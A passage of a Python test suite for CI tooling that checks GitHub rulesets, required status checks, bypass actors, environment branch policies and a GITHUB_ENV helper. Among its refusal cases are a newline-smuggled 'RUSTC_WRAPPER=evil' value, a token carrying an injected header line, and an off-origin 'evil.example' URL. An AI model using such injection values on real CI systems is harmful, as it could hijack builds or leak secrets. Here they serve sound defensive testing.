        self.assertEqual(self.run_tool("check_required_set.py")[0], 0)

    def test_check_required_set_refuses_a_malformed_manifest(self) -> None:
        self.put("required-set.json", _RS_A)
        for content in (
            None, b"", b"\xff\xfe", b"[]", b"checks: 5\n", b"checks:\n- 5\n", b"checks:\n- context: a\n",
            b"checks:\n- context: 1\n  disposition: gate\n", b"checks: [\n", b"checks: []\nchecks: []\n",
            b"checks:\n- context: a\n  disposition: gate\n  integration_id: 15368\n",
            b"checks:\n- context: a\n  disposition: gate\n- context: x\n  disposition: gate-external\n",
            b"checks:\n- context: a\n  disposition: gate\n- context: x\n  disposition: gate-external\n  integration_id: 0\n",
            b"checks:\n- context: a\n  disposition: gate\n- context: a\n  disposition: gate-external\n  integration_id: 7\n",
        ):
            with self.subTest(content=content):
                self.put("check-manifest.yml", content)
                self.assertFailsClosed("check_required_set.py")

    def test_check_required_set_refuses_a_malformed_required_set(self) -> None:
        self.put("check-manifest.yml", b"checks:\n- context: a\n  disposition: gate\n")
        for content in (
            None, b"", b"{", b"\xff\xfe", b"{}", b"[1]", b'"a"', b'["a"]', b'[{"context": "a"}]',
            b'[{"context": "a", "integration_id": "15368"}]', b'[{"context": "a", "integration_id": true}]',
            b'[{"context": "a", "integration_id": 15368, "app": 1}]', b'[{"context": "a", "integration_id": 1}]',
            b'[{"context": "a", "integration_id": 15368}, {"context": "a", "integration_id": 15368}]',
            b'[{"context": "a", "integration_id": 15368}, {"context": "b", "integration_id": 15368}]', b"[]",
        ):
            with self.subTest(content=content):
                self.put("required-set.json", content)
                self.assertFailsClosed("check_required_set.py")


    def test_check_required_set_matches_a_live_ruleset(self) -> None:
        self.put("check-manifest.yml", b"checks:\n- context: a\n  disposition: gate\n")
        self.put("required-set.json", _RS_A)
        self.put("rs.json", json.dumps(_ruleset()).encode())
        rc, stdout, _ = self.run_tool("check_required_set.py", "--live", os.path.join(self.dir, "rs.json"))
        self.assertEqual(rc, 0)
        self.assertIn("ruleset 22326541 match", stdout)
        # The viewer-dependent keys are pinned when present, not required.
        bare = {k: v for k, v in _ruleset().items() if k not in ("source_type", "current_user_can_bypass")}
        self.put("rs.json", json.dumps(bare).encode())
        self.assertEqual(self.run_tool("check_required_set.py", "--live", os.path.join(self.dir, "rs.json"))[0], 0)

    def test_check_required_set_refuses_a_drifted_live_ruleset(self) -> None:
        self.put("check-manifest.yml", b"checks:\n- context: a\n  disposition: gate\n")
        self.put("required-set.json", _RS_A)

        def checks(*items: dict) -> dict:
            return _ruleset(checks=list(items))

        rsc = _status_rule([])
        without_queue = _with_rules(("merge_queue", None))
        # Derived from the pin, so raising the pin never turns a drift into
        # the pinned value itself.
        build_pin = _queue_pin("max_entries_to_build")
        self.assertIsInstance(build_pin, int)
        for label, rs in (
            ("missing context", checks()),
            ("extra context", checks(_PAIR_A, {"context": "b", "integration_id": 15368})),
            ("no integration", checks({"context": "a"})),
            ("other integration", checks({"context": "a", "integration_id": 1})),
            ("null integration", checks({"context": "a", "integration_id": None})),
            ("repeated context", checks(_PAIR_A, _PAIR_A)),
            ("disabled", _ruleset(enforcement="disabled")),
            ("evaluate", _ruleset(enforcement="evaluate")),
            ("tag target", _ruleset(target="tag")),
            ("other ruleset", _ruleset(id=1)),
            ("not the default branch", _ruleset(conditions={"ref_name": {"include": ["refs/heads/x"], "exclude": []}})),
            ("excludes a ref", _ruleset(conditions={"ref_name": {"include": ["~DEFAULT_BRANCH"], "exclude": ["x"]}})),
            ("no conditions", _ruleset(conditions=None)),
            ("no status rule", _with_rules(("required_status_checks", None))),
            ("two status rules", _ruleset(rules=_ruleset()["rules"] + [rsc])),
            ("no merge queue", without_queue),
            ("no deletion rule", _with_rules(("deletion", None))),
            ("a bypass actor", _ruleset(bypass_actors=[{"actor_id": 5, "actor_type": "RepositoryRole", "bypass_mode": "always"}])),
            ("viewer can bypass", _ruleset(current_user_can_bypass="always")),
            ("organization ruleset", _ruleset(source_type="Organization")),
            ("strict policy on", _with_rules(("required_status_checks", _status_rule(strict_required_status_checks_policy=True)))),
            ("strict policy as 0", _with_rules(("required_status_checks", _status_rule(strict_required_status_checks_policy=0)))),
            ("not enforced on create", _with_rules(("required_status_checks", _status_rule(do_not_enforce_on_create=True)))),
            ("status param unread", _with_rules(("required_status_checks", _status_rule(frob=1)))),
            ("status param missing", _with_rules(("required_status_checks", {"type": "required_status_checks", "parameters": {"required_status_checks": [_PAIR_A]}}))),
            ("head-green queue", _with_rules(("merge_queue", _queue_rule(grouping_strategy="HEADGREEN")))),
            ("queue param unread", _with_rules(("merge_queue", _queue_rule(frob=1)))),
            ("queue param mistyped", _with_rules(("merge_queue", _queue_rule(max_entries_to_build=str(build_pin))))),
            ("queue built wider", _with_rules(("merge_queue", _queue_rule(max_entries_to_build=build_pin + 1)))),
            ("queue built narrower", _with_rules(("merge_queue", _queue_rule(max_entries_to_build=build_pin - 1)))),
            ("queue timeout changed", _with_rules(("merge_queue", _queue_rule(check_response_timeout_minutes=90)))),
            ("review param unread", _with_rules(("pull_request", _pr_rule(frob=True)))),
            ("review param mistyped", _with_rules(("pull_request", _pr_rule(required_approving_review_count=True)))),
            ("review thread resolution off", _with_rules(("pull_request", _pr_rule(required_review_thread_resolution=False)))),
            ("deletion with parameters", _with_rules(("deletion", {"type": "deletion", "parameters": {}}))),
            ("unexamined rule type", _ruleset(rules=_ruleset()["rules"] + [{"type": "update"}])),
            ("untyped rule", _ruleset(rules=_ruleset()["rules"] + [{}])),
            ("unexamined top-level key", _ruleset(frob=1)),
            ("unexamined condition", _ruleset(conditions={"ref_name": {"include": ["~DEFAULT_BRANCH"], "exclude": []}, "repository_name": {}})),
            ("unexamined ref key", _ruleset(conditions={"ref_name": {"include": ["~DEFAULT_BRANCH"], "exclude": [], "x": 1}})),
            ("no bypass_actors", {k: v for k, v in _ruleset().items() if k != "bypass_actors"}),
            ("rules not a list", _ruleset(rules={})),
            ("not an object", []),
        ):
            with self.subTest(label=label):
                self.put("rs.json", json.dumps(rs).encode())
                self.assertFailsClosed("check_required_set.py", "--live", os.path.join(self.dir, "rs.json"))
        for content in (None, b"", b"{"):
            with self.subTest(content=content):
                self.put("rs.json", content)
                self.assertFailsClosed("check_required_set.py", "--live", os.path.join(self.dir, "rs.json"))

    # ---- --render-put: the one ruleset PUT body ------------------------

    def _render_put(self, rs: object) -> tuple[int, str, str]:
        self.put("rs.json", json.dumps(rs).encode())
        return self.run_tool("check_required_set.py", "--render-put", os.path.join(self.dir, "rs.json"))

    def test_render_put_refuses_an_unparsed_live_body(self) -> None:
        self.put("check-manifest.yml", b"checks:\n- context: a\n  disposition: gate\n")
        self.put("required-set.json", _RS_A)
        for label, rs in (
            ("unexamined top-level key", _ruleset(frob=1)),
            ("a bypass actor", _ruleset(bypass_actors=[{"actor_id": 5, "actor_type": "RepositoryRole", "bypass_mode": "always"}])),
            ("no bypass_actors", {k: v for k, v in _ruleset().items() if k != "bypass_actors"}),
            ("disabled", _ruleset(enforcement="disabled")),
            ("unexamined rule type", _ruleset(rules=_ruleset()["rules"] + [{"type": "update"}])),
            ("malformed pair", _ruleset(checks=[{"context": "a"}])),
            ("not an object", []),
        ):
            with self.subTest(label=label):
                self.put("rs.json", json.dumps(rs).encode())
                self.assertFailsClosed("check_required_set.py", "--render-put", os.path.join(self.dir, "rs.json"))
        for content in (None, b"", b"{"):
            with self.subTest(content=content):
                self.put("rs.json", content)
                self.assertFailsClosed("check_required_set.py", "--render-put", os.path.join(self.dir, "rs.json"))

    def test_render_put_refuses_a_required_set_off_the_manifest(self) -> None:
        self.put("check-manifest.yml", b"checks:\n- context: a\n  disposition: gate\n- context: b\n  disposition: gate\n")
        for label, content in (("missing context", _RS_A), ("extra context", json.dumps(
            [{"context": c, "integration_id": 15368} for c in ("a", "b", "c")]).encode())):
            with self.subTest(label=label):
                self.put("required-set.json", content)
                self.put("rs.json", json.dumps(_ruleset()).encode())
                self.assertFailsClosed("check_required_set.py", "--render-put", os.path.join(self.dir, "rs.json"))

    def test_render_put_applies_the_required_set_to_a_drifted_body(self) -> None:
        self.put("check-manifest.yml", b"checks:\n- context: a\n  disposition: gate\n- context: b\n  disposition: gate\n")
        want = [{"context": "a", "integration_id": 15368}, {"context": "b", "integration_id": 15368}]
        self.put("required-set.json", json.dumps(want).encode())
        for label, live in (
            ("missing context", [_PAIR_A]),
            ("extra context", [*want, {"context": "z", "integration_id": 15368}]),
            ("other integration", [{"context": "a", "integration_id": 1}]),
            ("already applied", want),
        ):
            with self.subTest(label=label):
                rc, stdout, stderr = self._render_put(_ruleset(checks=live))
                self.assertEqual(rc, 0, stderr)
                body = json.loads(stdout)
                self.assertEqual(tuple(body), crs_put_keys())
                status = [r for r in body["rules"] if r["type"] == "required_status_checks"]
                self.assertEqual(len(status), 1)
                self.assertEqual(status[0]["parameters"]["required_status_checks"], want)
                # Every rule but the status rule is the live one, unchanged.
                self.assertEqual([r for r in body["rules"] if r["type"] != "required_status_checks"],
                                 [r for r in _ruleset()["rules"] if r["type"] != "required_status_checks"])
                # The body, re-read as the GET returns it, passes `--live`.
                self.put("rs.json", json.dumps({**body, "id": 22326541}).encode())
                self.assertEqual(self.run_tool("check_required_set.py", "--live", os.path.join(self.dir, "rs.json"))[0], 0)

    def test_check_required_set_fetch_needs_its_environment(self) -> None:
        self.put("check-manifest.yml", b"checks:\n- context: a\n  disposition: gate\n")
        self.put("required-set.json", _RS_A)
        self.assertFailsClosed("check_required_set.py", "--fetch")

    def test_check_required_set_fetch_admin_needs_its_environment(self) -> None:
        self.put("check-manifest.yml", b"checks:\n- context: a\n  disposition: gate\n")
        self.put("required-set.json", _RS_A)
        for env in ({}, {"REPO": "o/r"}, {"REPO": "o/r", "GH_TOKEN": ""}, {"GH_TOKEN": "tok"}, {"REPO": "", "GH_TOKEN": "tok"}):
            with self.subTest(env=env):
                self.assertFailsClosed("check_required_set.py", "--fetch-admin", env=env)

    def test_check_required_set_fetch_admin_never_prints_the_token(self) -> None:
        self.put("check-manifest.yml", b"checks:\n- context: a\n  disposition: gate\n")
        self.put("required-set.json", _RS_A)
        sentinel = "sentinel-token-3f9c"
        for token in (sentinel, f"{sentinel}\nX-Injected: 1", f"{sentinel} {sentinel}", f"{sentinel}\u00e9"):
            with self.subTest(token=token):
                # An unreachable origin: the read fails after the token is in hand.
                env = {"REPO": "o/r", "GH_TOKEN": token, "GITHUB_API_URL": "https://127.0.0.1:1"}
                stderr = self.assertFailsClosed("check_required_set.py", "--fetch-admin", env=env)
                self.assertNotIn(sentinel, stderr)

    def _stub_api(self, rs: object, env: object = _ENV_MAIN_ONLY, policies: object = _POLICIES_MAIN,
                  refuse: tuple[str, ...] = ()) -> dict[str, str]:
        """Replace `trust_roots` with an `Api` whose GET returns `env` for the
        admin-read environment, `policies` for its branch policies, and `rs`
        for the ruleset; any other path is refused, and every path in
        `refuse` answers HTTP 403."""
        self.put("check-manifest.yml", b"checks:\n- context: a\n  disposition: gate\n")
        self.put("required-set.json", _RS_A)
        bodies = {
            "environments/ruleset-admin-read": env,
            "environments/ruleset-admin-read/deployment-branch-policies": policies,
            "rulesets/22326541": rs,
        }
        bodies = {path: body for path, body in bodies.items() if path not in refuse}
        self.put("bodies.json", json.dumps({"bodies": bodies, "refuse": list(refuse)}).encode())
        self.put(
            "trust_roots.py",
            b"import json, os\n"
            b"class Refused(Exception):\n    pass\n"
            b"class HttpStatus(Refused):\n"
            b"    def __init__(self, url, status):\n"
            b"        super().__init__(f'GET {url} failed: HTTP {status}')\n"
            b"        self.status = status\n"
            b"class Api:\n"
            b"    def __init__(self, base, repo, token):\n        pass\n"
            b"    def get(self, path):\n"
            b"        with open(os.path.join(os.path.dirname(os.path.abspath(__file__)), 'bodies.json')) as f:\n"
            b"            stub = json.load(f)\n"
            b"        bodies = stub['bodies']\n"
            b"        if path in stub['refuse']:\n"
            b"            raise HttpStatus(path, 403)\n"
            b"        if path not in bodies:\n"
            b"            raise Refused('unexpected path ' + path)\n"
            b"        return bodies[path]\n",
        )
        return {"REPO": "o/r", "GH_TOKEN": "tok"}

    def test_check_required_set_fetch_admin_admits_a_main_only_environment(self) -> None:
        rc, stdout, stderr = self.run_tool("check_required_set.py", "--fetch-admin", env=self._stub_api(_ruleset()))
        self.assertEqual(rc, 0, stderr)
        self.assertIn("ruleset 22326541 match", stdout)

    def test_check_required_set_fetch_admin_names_the_permission_an_unreadable_environment_needs(self) -> None:
        sentinel = "sentinel-token-7d2e"
        for refused in ("environments/ruleset-admin-read", "environments/ruleset-admin-read/deployment-branch-policies"):
            with self.subTest(refused=refused):
                env = {**self._stub_api(_ruleset(), refuse=(refused,)), "GH_TOKEN": sentinel}
                stderr = self.assertFailsClosed("check_required_set.py", "--fetch-admin", env=env)
                self.assertIn("cannot read environment 'ruleset-admin-read' (HTTP 403)", stderr)
                self.assertIn("Actions: read", stderr)
                self.assertIn("rate limit", stderr)
                self.assertIn("RECONCILIATION.md", stderr)
                self.assertNotIn(sentinel, stderr)

    def test_check_required_set_fetch_admin_refuses_an_environment_not_confined_to_main(self) -> None:
        def env_with(policy: object, name: str = "ruleset-admin-read", **extra: object) -> dict:
            return {"name": name, "can_admins_bypass": False, "deployment_branch_policy": policy, **extra}

        def policies(*items: dict, total: int | None = None) -> dict:
            return {"total_count": len(items) if total is None else total, "branch_policies": list(items)}

        main = {"name": "main", "type": "branch"}
        custom = {"protected_branches": False, "custom_branch_policies": True}
        cases = (
            # No environment, or another one.
            (None, None),
            ([], None),
            (env_with(custom, name="prod"), _POLICIES_MAIN),
            # Administrators may bypass the branch policy, or the flag is not the bool `False`.
            (env_with(custom, can_admins_bypass=True), _POLICIES_MAIN),
            (env_with(custom, can_admins_bypass=None), _POLICIES_MAIN),
            (env_with(custom, can_admins_bypass=0), _POLICIES_MAIN),
            (env_with(custom, can_admins_bypass="false"), _POLICIES_MAIN),
            ({"name": "ruleset-admin-read", "deployment_branch_policy": custom}, _POLICIES_MAIN),
            # Every branch may deploy.
            (env_with(None), None),
            (env_with("all"), None),
            # Protected-branches mode: with no classic protection rule every
            # branch may deploy, so it is not proof of `main` alone.
            (env_with({"protected_branches": True, "custom_branch_policies": False}), None),
            (env_with({"protected_branches": True, "custom_branch_policies": False}), _POLICIES_MAIN),
            # Neither mode, or both.
            (env_with({"protected_branches": False, "custom_branch_policies": False}), None),
            (env_with({"protected_branches": True, "custom_branch_policies": True}), _POLICIES_MAIN),
            (env_with({"protected_branches": "true", "custom_branch_policies": False}), None),
            (env_with({"protected_branches": 0, "custom_branch_policies": 1}), _POLICIES_MAIN),
            # A mode field missing, or one this check does not examine.
            (env_with({"custom_branch_policies": True}), _POLICIES_MAIN),
            (env_with({"protected_branches": False}), _POLICIES_MAIN),
            (env_with({}), _POLICIES_MAIN),
            (env_with({**custom, "tag_policies": True}), _POLICIES_MAIN),
            # Custom policies other than exactly the branch `main`.
            (env_with(custom), None),
            (env_with(custom), policies()),
            (env_with(custom), policies(main, {"name": "release/*", "type": "branch"})),
            (env_with(custom), policies(main, total=2)),
            (env_with(custom), policies({"name": "*", "type": "branch"})),
            (env_with(custom), policies({"name": "main*", "type": "branch"})),
            (env_with(custom), policies({"name": "main", "type": "tag"})),
            (env_with(custom), {"total_count": 1, "branch_policies": main}),
            (env_with(custom), {"total_count": True, "branch_policies": [main]}),
            (env_with(custom), {"branch_policies": [main]}),
            (env_with(custom), [main]),
        )
        for env, pol in cases:
            with self.subTest(env=env, policies=pol):
                stderr = self.assertFailsClosed("check_required_set.py", "--fetch-admin", env=self._stub_api(_ruleset(), env, pol))
                self.assertIn("RECONCILIATION.md", stderr)
        # The workflow-token read proves no environment: it never reads one.
        rc, _, stderr = self.run_tool("check_required_set.py", "--fetch", env=self._stub_api(_ruleset(), None, None))
        self.assertEqual(rc, 0, stderr)

    def test_check_required_set_fetch_admin_refuses_a_body_without_bypass_actors(self) -> None:
        env = self._stub_api({k: v for k, v in _ruleset().items() if k != "bypass_actors"})
        stderr = self.assertFailsClosed("check_required_set.py", "--fetch-admin", env=env)
        self.assertIn("lacks bypass_actors", stderr)
        self.assertIn("Administration: read", stderr)
        # The workflow-token read cannot see the list, so it is not its proof.
        rc, _, stderr = self.run_tool("check_required_set.py", "--fetch", env=env)
        self.assertEqual(rc, 0, stderr)

    def test_check_required_set_fetch_admin_refuses_a_bypass_actor(self) -> None:
        actor = [{"actor_id": 5, "actor_type": "RepositoryRole", "bypass_mode": "always"}]
        env = self._stub_api(_ruleset(bypass_actors=actor))
        self.assertFailsClosed("check_required_set.py", "--fetch-admin", env=env)

    def test_check_required_set_fetch_admin_refuses_a_drifted_set(self) -> None:
        env = self._stub_api(_ruleset(checks=[{"context": "b", "integration_id": 15368}]))
        self.assertFailsClosed("check_required_set.py", "--fetch-admin", env=env)

    def test_check_required_set_fetch_admin_passes_a_matching_body(self) -> None:
        env = self._stub_api(_ruleset())
        rc, stdout, stderr = self.run_tool("check_required_set.py", "--fetch-admin", env=env)
        self.assertEqual(rc, 0, stderr)
        self.assertIn("ruleset 22326541 match", stdout)

    def test_fetch_admin_is_exclusive_with_the_other_modes(self) -> None:
        self.put("check-manifest.yml", b"checks:\n- context: a\n  disposition: gate\n")
        self.put("required-set.json", _RS_A)
        for other in (("--fetch",), ("--write",), ("--live", "x")):
            with self.subTest(other=other):
                rc, stdout, _ = self.run_tool("check_required_set.py", "--fetch-admin", *other)
                self.assertNotEqual(rc, 0)
                self.assertEqual(stdout, "")

    def test_repo_admin_read_workflow_is_schedule_only(self) -> None:
        import strict_yaml

        path = os.path.join(HERE, "..", "workflows", "ruleset-admin-read.yml")
        with open(path, encoding="utf-8") as f:
            doc = strict_yaml.safe_load(f)
        on = doc.get(True, doc.get("on"))
        self.assertEqual(set(on), {"schedule"})
        (job,) = doc["jobs"].values()
        self.assertEqual(job["steps"][-1]["run"], "python3 .github/ci/check_required_set.py --fetch-admin")
        self.assertEqual(job["steps"][-1]["env"]["GH_TOKEN"], "${{ secrets.RULESET_READ_TOKEN }}")

    def test_a_non_admin_read_leaves_bypass_actors_to_the_admin_read(self) -> None:
        spec = importlib.util.spec_from_file_location("check_required_set", os.path.join(HERE, "check_required_set.py"))
        crs = importlib.util.module_from_spec(spec)
        sys.modules[spec.name] = crs
        self.addCleanup(sys.modules.pop, spec.name, None)
        spec.loader.exec_module(crs)
        unseen = {k: v for k, v in _ruleset().items() if k != "bypass_actors"}
        self.assertEqual(crs.parse_ruleset(unseen, admin_read=False).required, (("a", 15368),))
        with self.assertRaises(crs.Refused):
            crs.parse_ruleset(unseen, admin_read=True)
        actor = [{"actor_id": 5, "actor_type": "RepositoryRole", "bypass_mode": "always"}]
        for admin_read in (False, True):
            with self.subTest(admin_read=admin_read), self.assertRaises(crs.Refused):
                crs.parse_ruleset(_ruleset(bypass_actors=actor), admin_read=admin_read)
            with self.subTest(admin_read=admin_read, viewer="always"), self.assertRaises(crs.Refused):
                crs.parse_ruleset(_ruleset(current_user_can_bypass="always"), admin_read=admin_read)

    def _crs(self) -> object:
        spec = importlib.util.spec_from_file_location("check_required_set", os.path.join(HERE, "check_required_set.py"))
        crs = importlib.util.module_from_spec(spec)
        sys.modules[spec.name] = crs
        self.addCleanup(sys.modules.pop, spec.name, None)
        spec.loader.exec_module(crs)
        return crs

    def test_an_env_read_names_the_permission_only_for_a_token_refusal(self) -> None:
        import trust_roots as tr

        crs = self._crs()
        sentinel = "sentinel-token-9a41"
        url = "https://api.github.com/repos/o/r/environments/ruleset-admin-read"
        hinted = [tr.HttpStatus(url, code) for code in (401, 403, 404)]
        unhinted = [
            tr.HttpStatus(url, 500),
            tr.HttpStatus(url, 502),
            tr.HttpStatus(url, 422),
            tr.OffOrigin("https://evil.example/x"),
            tr.TooLarge(url, "16 bytes"),
            tr.Transport(url, ConnectionResetError("reset")),
            tr.Malformed(f"GET {url}: response is not JSON"),
        ]

        class FakeApi:
            def __init__(self, base: str, repo: str, token: str, *, fail: Exception) -> None:
                self.fail = fail

            def get(self, path: str) -> object:
                raise self.fail

        env = {"REPO": "o/r", "GH_TOKEN": sentinel}
        for fail in hinted + unhinted:
            with self.subTest(fail=fail), mock.patch.dict(os.environ, env), mock.patch.object(
                tr, "Api", lambda b, r, t, fail=fail: FakeApi(b, r, t, fail=fail)
            ):
                with self.assertRaises(crs.Refused) as cm:
                    crs.fetch_live(admin=True)
                msg = str(cm.exception)
                self.assertIn("cannot read environment 'ruleset-admin-read'", msg)
                self.assertNotIn(sentinel, msg)
                if fail in hinted:
                    self.assertIn(f"HTTP {fail.status}", msg)
                    self.assertIn("RECONCILIATION.md", msg)
                    if fail.status == 401:
                        self.assertIn("invalid or expired", msg)
                        self.assertNotIn(crs.ENV_READ_PERMISSION, msg)
                    else:
                        self.assertIn(crs.ENV_READ_PERMISSION, msg)
                        self.assertNotIn("invalid or expired", msg)
                    self.assertEqual("rate limit" in msg, fail.status == 403)
                    self.assertEqual("does not exist" in msg, fail.status == 404)
                else:
                    self.assertNotIn(crs.ENV_READ_PERMISSION, msg)
                    self.assertNotIn("RULESET_READ_TOKEN", msg)
                    self.assertIn(str(fail), msg)

    def test_the_admin_ruleset_read_needs_the_parsed_policy(self) -> None:
        crs = self._crs()
        reads: list[str] = []

        class FakeApi:
            def get(self, path: str) -> object:
                reads.append(path)
                return _ruleset()

        for proof in (None, True, "CustomMainOnly", object(), crs.CustomMainOnly):
            with self.subTest(proof=proof), self.assertRaises(crs.Refused):
                crs.read_ruleset(FakeApi(), proof)
        self.assertEqual(reads, [])
        proof = crs.parse_env_policy(_ENV_MAIN_ONLY, lambda: _POLICIES_MAIN)
        self.assertEqual(crs.read_ruleset(FakeApi(), proof), _ruleset())
        self.assertEqual(reads, ["rulesets/22326541"])

    def test_the_env_policy_proof_is_minted_only_by_its_parse(self) -> None:
        crs = self._crs()
        with self.assertRaises(TypeError):
            crs.CustomMainOnly()  # type: ignore[call-arg]
        for key in (None, object(), True, "_KEY"):
            with self.subTest(key=key), self.assertRaises(crs.Refused):
                crs.CustomMainOnly(key=key)
        with self.assertRaises(TypeError):
            crs.CustomMainOnly(crs._KEY)
        self.assertIsInstance(crs.parse_env_policy(_ENV_MAIN_ONLY, lambda: _POLICIES_MAIN), crs.CustomMainOnly)

    def test_a_refused_admin_ruleset_read_says_what_the_status_means(self) -> None:
        import trust_roots as tr

        crs = self._crs()
        url = "https://api.github.com/repos/o/r/rulesets/22326541"

        class FakeApi:
            def __init__(self, fail: Exception) -> None:
                self.fail = fail

            def get(self, path: str) -> object:
                raise self.fail

        proof = crs.parse_env_policy(_ENV_MAIN_ONLY, lambda: _POLICIES_MAIN)
        for status, want, unwanted in (
            (401, "invalid or expired", crs.RULESET_READ_PERMISSION),
            (403, crs.RULESET_READ_PERMISSION, "invalid or expired"),
            (404, crs.RULESET_READ_PERMISSION, "invalid or expired"),
            (500, "HTTP 500", crs.RULESET_READ_PERMISSION),
        ):
            with self.subTest(status=status), self.assertRaises(crs.Refused) as cm:
                crs.read_ruleset(FakeApi(tr.HttpStatus(url, status)), proof)
            msg = str(cm.exception)
            self.assertIn("cannot read ruleset 22326541", msg)
            self.assertIn(want, msg)
            self.assertNotIn(unwanted, msg)
            self.assertNotIn(crs.ENV_READ_PERMISSION, msg)

    def test_branch_policies_are_a_closed_shape(self) -> None:
        crs = self._crs()
        main = {"id": 1, "node_id": "GBP_1", "name": "main", "type": "branch"}

        def parse(policies: object) -> object:
            return crs.parse_env_policy(_ENV_MAIN_ONLY, lambda: policies)

        for item in (main, {"name": "main", "type": "branch"}, {"id": 7, "name": "main", "type": "branch"}):
            with self.subTest(admitted=item):
                self.assertIsInstance(parse({"total_count": 1, "branch_policies": [item]}), crs.CustomMainOnly)
        refused = (
            {"total_count": 1, "branch_policies": [main], "extra": 1},
            {"total_count": 1},
            {"branch_policies": [main]},
            {"total_count": 1.0, "branch_policies": [main]},
            {"total_count": 1, "branch_policies": (main,)},
            {"total_count": 1, "branch_policies": [main, main]},
            {"total_count": 1, "branch_policies": ["main"]},
            {"total_count": 1, "branch_policies": [{**main, "pattern": "*"}]},
            {"total_count": 1, "branch_policies": [{"name": "main"}]},
            {"total_count": 1, "branch_policies": [{"type": "branch"}]},
            {"total_count": 1, "branch_policies": [{**main, "id": "1"}]},
            {"total_count": 1, "branch_policies": [{**main, "id": True}]},
            {"total_count": 1, "branch_policies": [{**main, "node_id": 1}]},
            {"total_count": 1, "branch_policies": [{**main, "name": "Main"}]},
            {"total_count": 1, "branch_policies": [{**main, "type": "tag"}]},
        )
        for policies in refused:
            with self.subTest(refused=policies), self.assertRaises(crs.Refused) as cm:
                parse(policies)
            self.assertIn("RECONCILIATION.md", str(cm.exception))

    def test_the_admin_read_token_permissions_have_one_home(self) -> None:
        crs = self._crs()
        with open(os.path.join(HERE, "RECONCILIATION.md"), encoding="utf-8") as f:
            doc = " ".join(f.read().split())
        listed = " and ".join(f"`{p}`" for p in crs.ADMIN_READ_TOKEN_PERMISSIONS)
        self.assertIn(f"exactly the repository permissions {listed}", doc)
        with open(os.path.join(HERE, "..", "workflows", "ruleset-admin-read.yml"), encoding="utf-8") as f:
            header = f.read()
        self.assertIn(".github/ci/RECONCILIATION.md", header)
        for permission in crs.ADMIN_READ_TOKEN_PERMISSIONS:
            name = permission.split(":")[0]
            with self.subTest(permission=permission):
                self.assertNotIn(f"{name}:", header)

    def test_repo_required_set_is_the_derived_set(self) -> None:
        import subprocess

        proc = subprocess.run(
            [sys.executable, os.path.join(HERE, "check_required_set.py")], capture_output=True, text=True, check=False
        )
        self.assertEqual(proc.returncode, 0, proc.stderr)


class TestGithubEnvHelper(unittest.TestCase):
    """The helper re-checks its own contract at run time (defence in depth)."""

    HELPER = os.path.join(HERE, "github-env.sh")

    def setUp(self) -> None:
        self._tmpdir = tempfile.TemporaryDirectory()
        self.addCleanup(self._tmpdir.cleanup)
        self.env_file = os.path.join(self._tmpdir.name, "env")
        open(self.env_file, "w").close()

    def run_helper(self, *args: str) -> int:
        import subprocess

        env = {"PATH": os.environ.get("PATH", "/usr/bin:/bin"), "GITHUB_ENV": self.env_file}
        return subprocess.run(["bash", self.HELPER, *args], env=env, capture_output=True, check=False).returncode

    def written(self) -> str:
        with open(self.env_file) as f:
            return f.read()

    def test_allowlisted_key_is_written(self) -> None:
        self.assertEqual(self.run_helper("CI_JOB_BIN_NAME", "ipe"), 0)
        self.assertEqual(self.written(), "CI_JOB_BIN_NAME=ipe\n")

    def test_refusals_write_nothing(self) -> None:
        for args in (
            ("OTHER_KEY", "x"),
            ("CI_JOB_OTHER", "x"),
            ("CI_JOB_", "x"),
            ("RUSTC_WRAPPER", "sccache"),
            ("ci_job_bin_name", "x"),
            ("BIN_NAME", "x"),
            ("# Keys", "x"),
            ("CI_JOB_BIN_NAME", "ipe\nRUSTC_WRAPPER=evil"),
            ("CI_JOB_BIN_NAME", "ipe\r"),
            ("CI_JOB_BIN_NAME",),
            ("CI_JOB_BIN_NAME", "a", "b"),
        ):
            with self.subTest(args=args):
                self.assertNotEqual(self.run_helper(*args), 0)
                self.assertEqual(self.written(), "")


class TestDeterministicSetMasking(unittest.TestCase):
    """A deterministic check step runs unmasked, and its job's failure is
    never ignored (a job-level `if:` only skips, which never fires the
    cancel)."""

    def errors_for(self, job_extra: str, step_extra: str = "") -> list[str]:
        vm = verify_manifest
        with tempfile.TemporaryDirectory() as tmp:
            _write(
                os.path.join(tmp, "workflows", "ci.yml"),
                "name: ci\non: push\njobs:\n"
                "  clippy:\n    runs-on: ubuntu-latest\n" + textwrap.indent(job_extra, "    ")
                + "    steps:\n      - name: Run clippy\n        run: cargo clippy\n"
                + textwrap.indent(step_extra, "        ")
                + f"  {vm.CANCEL_WATCHER_JOB_ID}:\n    name: cancel\n    needs: [clippy]\n"
                "    runs-on: ubuntu-latest\n    steps:\n      - run: echo cancel\n",
            )
            errors: list[str] = []
            with mock.patch.object(
                vm, "load_deterministic_checks", lambda errs, root: [("clippy", "Run clippy")]
            ):
                vm.check_deterministic_set(_load(tmp, errors), errors)
            return errors

    def test_unmasked_check_and_a_path_filter_if_pass(self) -> None:
        self.assertEqual(self.errors_for(""), [])
        self.assertEqual(self.errors_for("if: needs.changes.outputs.code == 'true'\n"), [])

    def test_job_level_continue_on_error_is_refused(self) -> None:
        for value in ("true", "${{ true }}", "false"):
            with self.subTest(value=value):
                errors = self.errors_for(f"continue-on-error: {value}\n")
                self.assertTrue(any("job-level `continue-on-error:`" in e for e in errors), errors)

    def test_masked_check_step_is_refused(self) -> None:
        for extra in ("if: always()\n", "continue-on-error: true\n"):
            with self.subTest(extra=extra):
                errors = self.errors_for("", extra)
                self.assertTrue(any("must run unconditionally" in e for e in errors), errors)


_MQ_OK = """\
on:
  push:
    branches: [main]
  pull_request:
  merge_group:
permissions:
  contents: read
jobs:
  full:
    runs-on: ubuntu-latest
    if: needs.changes.outputs.code == 'true' || (github.event_name != 'pull_request' && github.event_name != 'merge_group')
    steps:
      - run: echo full
  cancel:
    runs-on: ubuntu-latest
    if: >-
      failure() &&
      github.event_name == 'pull_request' &&
      github.event.pull_request.head.repo.full_name == github.repository
    permissions:
      actions: write
    steps:
      - run: echo cancel
"""


_ADMIN_FILE = "ruleset-admin-read.yml"


def _admin_read(*, extra: str = "", ref: str = "${{ secrets.RULESET_READ_TOKEN }}", job: str = "ruleset-admin-read",
                env: str = "    environment: ruleset-admin-read\n") -> str:
    """A schedule-only workflow whose job `job` reads the admin-read secret."""
    return (
        f"on:\n  schedule:\n    - cron: '30 4 * * *'\n{extra}permissions:\n  contents: read\n"
        f"jobs:\n  {job}:\n    runs-on: ubuntu-latest\n{env}    steps:\n"
        f"      - run: echo x\n        env:\n          T: {ref}\n"
    )


